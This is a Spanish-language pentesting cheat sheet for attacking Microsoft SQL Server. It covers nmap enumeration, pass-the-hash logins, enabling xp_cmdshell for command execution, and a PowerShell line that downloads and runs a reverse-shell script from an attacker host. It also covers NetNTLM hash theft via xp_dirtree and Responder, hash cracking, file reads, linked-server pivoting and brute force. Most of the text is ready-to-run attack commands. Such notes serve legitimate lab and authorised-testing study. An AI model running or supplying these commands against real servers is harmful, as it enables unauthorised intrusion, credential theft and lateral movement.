# Microsoft SQL Server (1433, 1434/udp browser)

> Base de datos de Microsoft, muy presente en entornos Windows/AD. Lo potente es que un login con privilegios puede **ejecutar comandos del sistema** (`xp_cmdshell`) y **robar el hash NetNTLM** del servicio (para relay/crackeo).
> Qué buscamos: **login** (`sa`, credenciales, auth de Windows), **RCE vía xp_cmdshell**, **captura de hash**, y relaciones entre servidores (links).

## 🧭 Ruta rápida

1. `ms-sql-ntlm-info` te da **dominio/equipo** aunque no tengas credenciales.
2. Prueba **acceso** (`sa`, credenciales, Windows auth).
3. Si eres **sysadmin** → habilita `xp_cmdshell` → RCE.
4. Si no → **captura el hash NetNTLM** (`xp_dirtree \\LHOST\share` + responder) para crackear/relay.
5. Revisa **servidores enlazados** (pivot a otros MSSQL).
- **Deja MSSQL y pasa al siguiente si:** sin acceso y sin hash capturable (vuelve con credenciales).

---

## 1. Detección y versión

```bash
nmap -p1433 -sV -sC $IP
nmap -p1433 --script "ms-sql-info,ms-sql-ntlm-info,ms-sql-empty-password" $IP
# el puerto UDP 1434 (SQL Browser) revela instancias con nombre
sudo nmap -sU -p1434 --script ms-sql-info $IP
```
`ms-sql-ntlm-info` suele filtrar el **nombre de dominio/equipo** aunque no tengas credenciales.

## 2. Acceso

```bash
# autenticación SQL (sa u otro)
impacket-mssqlclient <user>:<pass>@$IP
# autenticación de Windows (dominio)
impacket-mssqlclient $DOMAIN/<user>:<pass>@$IP -windows-auth
# por hash (pass-the-hash)
impacket-mssqlclient $DOMAIN/<user>@$IP -hashes :<nthash> -windows-auth
# netexec
nxc mssql $IP -u <user> -p <pass>
nxc mssql $IP -u <user> -p <pass> --local-auth
```

**Opciones:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `-windows-auth` | — | autenticación de Windows/dominio (en vez de SQL) |
| `-hashes :NT` | — | pass-the-hash con el hash NT |
| `--local-auth` | — | cuenta local del equipo, no del dominio |
Credenciales por defecto a probar: `sa` con contraseña vacía o débil.

## 3. Enumeración dentro de MSSQL

```sql
SELECT @@version;
SELECT system_user;            -- quién soy (login)
SELECT user_name();            -- usuario de BD
SELECT name FROM sys.databases;
-- cambiar de base
USE <db>;
SELECT name FROM sys.tables;
SELECT * FROM <tabla>;
-- logins y roles
SELECT name, sysadmin FROM sys.syslogins;
-- ¿soy sysadmin?
SELECT IS_SRVROLEMEMBER('sysadmin');
-- impersonar otro login (si tengo IMPERSONATE)
EXECUTE AS LOGIN = 'sa'; SELECT system_user;
```
En `impacket-mssqlclient` puedes anteponer `enum_db`, `enum_logins`, `enum_impersonate`, etc.

## 4. Ejecución de comandos (xp_cmdshell)

```sql
-- habilitar xp_cmdshell (requiere sysadmin)
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'powershell -c "IEX(New-Object Net.WebClient).DownloadString(''http://LHOST/rev.ps1'')"';
```
En `impacket-mssqlclient`: `enable_xp_cmdshell` y luego `xp_cmdshell whoami`.

## 5. Robo de hash NetNTLM (relay o crackeo)

Forzando al servicio a autenticarse contra tu máquina:

```bash
# En Kali:
sudo responder -I tun0
# En MSSQL:
EXEC xp_dirtree '\\LHOST\share';       -- o xp_fileexist / xp_subdirs
# Responder captura el hash NetNTLMv2 del usuario del servicio → crackea o relay
hashcat -m 5600 hash.txt rockyou.txt
```

## 6. Lectura de ficheros / links entre servidores

```sql
-- leer un fichero (con permisos)
SELECT * FROM OPENROWSET(BULK N'C:\Windows\win.ini', SINGLE_CLOB) AS x;
-- servidores enlazados (pivot a otros MSSQL)
EXEC sp_linkedservers;
SELECT * FROM master..sysservers;
-- ejecutar en el servidor enlazado
EXEC ('xp_cmdshell ''whoami''') AT [SERVIDOR_ENLAZADO];
```

## 7. Fuerza bruta

```bash
nxc mssql $IP -u users.txt -p pass.txt
hydra -L users.txt -P pass.txt $IP mssql
```

## 8. Qué llevarte

- [ ] Versión y **dominio/equipo** (ms-sql-ntlm-info).
- [ ] ¿Login? (`sa`, credenciales, Windows auth).
- [ ] ¿Sysadmin? → `xp_cmdshell` → RCE.
- [ ] Hash NetNTLM capturable (xp_dirtree + responder).
- [ ] Servidores enlazados → posible pivot.
- [ ] Datos/credenciales volcados → `loot/`.
